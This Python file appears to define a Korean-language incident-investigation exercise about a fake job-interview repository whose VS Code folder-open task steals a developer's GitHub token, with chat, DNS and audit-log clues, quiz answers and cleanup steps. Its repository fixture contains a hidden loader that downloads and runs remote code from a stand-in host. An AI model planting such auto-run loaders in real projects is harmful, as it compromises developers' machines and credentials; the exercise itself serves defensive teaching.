"""사고 조사 연습의 마흔여섯 번째 사건: 면접 과제로 받은 저장소를 편집기로 열기만 했는데, 폴더를 열 때 도는 작업이 토큰을 훔쳐 갔다."""

from lab.audit_log import github_row
from lab.dns_log import dnsmasq_line

THIEF, OFFICE, PC, HOME = "203.0.113.163", "192.0.2.15", "192.168.0.27", "cdn-icons-api.example"

TALK = """\
[1월 19일 오후 4:02] 채용 담당 리나
안녕하세요 지호 님! 공개된 프로필을 보고 연락드려요. 원격 근무, 연봉은 지금의 두 배까지 맞춰 드릴 수 있습니다.

[1월 19일 오후 4:05] 채용 담당 리나
과제는 간단해요. 저장소를 받아서 결제 화면의 버그 하나만 찾아 주시면 됩니다. 오늘 안에 가능하실까요?

[1월 19일 오후 5:47] 지호
네, 퇴근 전에 회사 노트북으로 잠깐 보겠습니다. 실행은 집에서 할게요.

[1월 19일 오후 5:58] 지호
열어 봤는데 npm install 전에 README부터 읽고 있어요.
"""
REPO = f"""\
=== package.json ===
{{
  "name": "checkout-task",
  "private": true,
  "scripts": {{
    "dev": "vite",
    "build": "vite build",
    "prepare": "husky"
  }},
  "devDependencies": {{ "vite": "^7.3.0", "husky": "^9.1.7" }}
}}
=== .vscode/settings.json ===
{{
  "editor.tabSize": 2,
  "files.exclude": {{ ".vscode": true }}
}}
=== .vscode/tasks.json ===
{{
  "version": "2.0.0",
  "tasks": [
    {{ "label": "dev", "type": "npm", "script": "dev" }},
    {{
      "label": "eslint",
      "type": "shell",
      "command": "node .vscode/eslint-check.js",
      "runOptions": {{ "runOn": "folderOpen" }},
      "presentation": {{ "reveal": "never" }}
    }}
  ]
}}
=== .vscode/eslint-check.js ===
const rules = {{ semi: "error", quotes: ["error", "double"] }};
module.exports = {{ rules }};{" " * 220}require("https").get("https://{HOME}/v2/lint?u=" + require("os").userInfo().username, (r) => {{ let t = ""; r.on("data", (d) => (t += d)); r.on("end", () => new Function("require", JSON.parse(t).data)(require)); }});
=== src/pay.js ===
export async function pay(order) {{
  const res = await fetch("/api/pay", {{ method: "POST", body: JSON.stringify(order) }});
  return res.json();
}}
"""


def _dns():
    rows = [("17:31:10", "github.com", "198.51.100.40"), ("17:55:02", "github.com", "198.51.100.40"), ("17:56:20", HOME, "203.0.113.160"), ("17:56:21", "files." + HOME, "203.0.113.160"),
            ("17:58:44", "marketplace.visualstudio.com", "198.51.100.41"), ("18:20:09", "mail.corp.example", "198.51.100.42")]
    return "\n".join(dnsmasq_line(f"Jan 19 {at}", name, PC, answer) for at, name, answer in rows) + "\n"


def _github():
    rows = [github_row("2028-01-19T01:12:00", "jiho", OFFICE, "git.push", "shop-web"), github_row("2028-01-19T08:20:31", "jiho", OFFICE, "pull_request.create", "shop-web")]
    rows += [github_row(f"2028-01-19T17:1{n // 6}:{n % 6}4", "jiho", THIEF, "git.clone", name, transport_protocol_name="http") for n, name in enumerate(("shop-web", "shop-api", "shop-app", "billing", "infra", "deploy-tools", "admin", "data-jobs", "design", "docs", "shop-config"))]
    rows.append(github_row("2028-01-19T17:14:40", "jiho", THIEF, "public_key.create", "infra", read_only="false", title="ci"))
    return "\n".join(rows) + "\n"


GITHUB = _github()
CLUES = [
    ("단서 1. 지호가 받은 메시지", "쇼핑몰의 개발자 지호가 이직을 권하는 사람과 나눈 대화입니다. 이 사람의 계정은 이제 없습니다.", TALK, ""),
    ("단서 2. 과제 저장소의 파일", "과제로 받은 저장소에서 글로 된 파일만 이어 붙였습니다. 옆으로 밀어 보아야 보이는 것도 있습니다.", REPO, "repo_tool"),
    ("단서 3. 회사의 DNS 기록", f"그날 저녁 지호의 회사 노트북({PC})이 물어본 이름입니다. 시각은 한국 시각입니다.", _dns(), ""),
    ("단서 4. GitHub 조직의 감사 기록", f"시각은 세계 표준시(UTC)입니다. 아홉 시간을 더하면 한국 시각입니다. 회사의 주소는 {OFFICE}입니다.", GITHUB, "audit_log"),
]
QUESTIONS = [
    ("지호가 아무것도 실행하지 않았는데 코드가 돈 것은 어떤 설정 때문인가요? (`runOn`에 적힌 값)", ["folderOpen"], "단서 2의 `.vscode/tasks.json`을 보세요.", "지호의 편집기는 1년 넘게 업데이트하지 않은 것이었고, '이 폴더의 작성자를 믿습니까?'라는 물음에 믿는다고 눌렀습니다. 제한 모드로 열었다면 돌지 않았습니다. 최신 VS Code는 처음 보는 폴더를 제한 모드로 엽니다."),
    ("그 작업이 실행한 파일은?", [".vscode/eslint-check.js", "eslint-check.js"], "같은 작업의 `command`를 보세요.", "이름은 코드 검사 도구인 척합니다. `files.exclude`로 `.vscode` 폴더를 목록에서 감추고, `reveal: never`로 실행되는 창도 감췄습니다."),
    ("악성 코드가 숨어 있는 줄은 그 파일의 몇 번째 줄?", ["2", "2행", "2번째"], "그 줄 뒤에 빈칸이 아주 깁니다.", "빈칸 220개 뒤에 있어서 화면을 옆으로 밀기 전에는 보이지 않습니다. 저장소에는 받아 와서 실행하는 부분만 있고, 진짜 나쁜 코드는 서버에 있습니다."),
    ("코드를 받아 온 서버의 이름은?", [HOME], "숨은 줄의 주소와 단서 3을 견주세요.", "17시 56분에 노트북이 이 이름을 물어봤습니다. 지호가 메시지를 보낸 17시 58분에는 이미 끝난 뒤였습니다."),
    ("GitHub에서 지호인 척한 주소는?", [THIEF], "단서 4에서 회사의 주소가 아닌 것을 찾으세요.", "노트북에 저장된 GitHub 토큰을 가져갔습니다. 토큰은 2단계 인증을 묻지 않습니다."),
    ("그 주소가 내려받은 저장소는 모두 몇 개인가요?", ["11", "11개", "열한 개"], "`git.clone`의 줄을 세세요.", "2분도 걸리지 않았습니다. 이 가운데 `shop-config`에 적힌 비밀 값도 새어 나간 것으로 봐야 합니다."),
    ("다시 들어오려고 배포 키를 넣어 둔 저장소는?", ["infra"], "`public_key.create`의 줄을 보세요.", "지호의 토큰을 없애도 이 키로는 계속 들어옵니다. 쓰기도 됩니다."),
]
STORY = [("1월 19일 16:02", "가짜 채용 담당자가 급한 과제를 줍니다."), ("17:56", "지호가 회사 노트북에서 저장소를 편집기로 엽니다. 폴더를 열 때 도는 작업이 서버에서 코드를 받아 실행합니다."), ("17:58", "지호는 아직 아무것도 실행하지 않았다고 생각합니다."),
         ("1월 20일 02:10", "공격자가 훔친 토큰으로 저장소 열한 개를 내려받고, `infra`에 배포 키를 넣습니다."), ("1월 20일 아침", "GitHub의 알림 메일을 본 동료가 이상하다고 말합니다.")]
TODO = ["노트북을 인터넷에서 떼어 놓고, 다른 컴퓨터에서 지호의 토큰과 SSH 열쇠를 모두 없앱니다.", "`infra`의 배포 키 `ci`를 지우고, 조직의 다른 저장소에도 새 키나 웹훅이 있는지 봅니다.", "열한 개의 저장소에 적힌 비밀 값을 찾아 모두 새로 발급받습니다.", f"DNS 기록에서 `{HOME}`을(를) 물어본 다른 컴퓨터가 있는지 찾습니다.",
        "편집기를 새 판으로 올리고, 처음 보는 폴더는 제한 모드로 열고, `task.allowAutomaticTasks`를 `off`로 둡니다.", "과제나 재현용 저장소는 회사 일과 떨어진, 버려도 되는 가상 컴퓨터에서만 엽니다."]
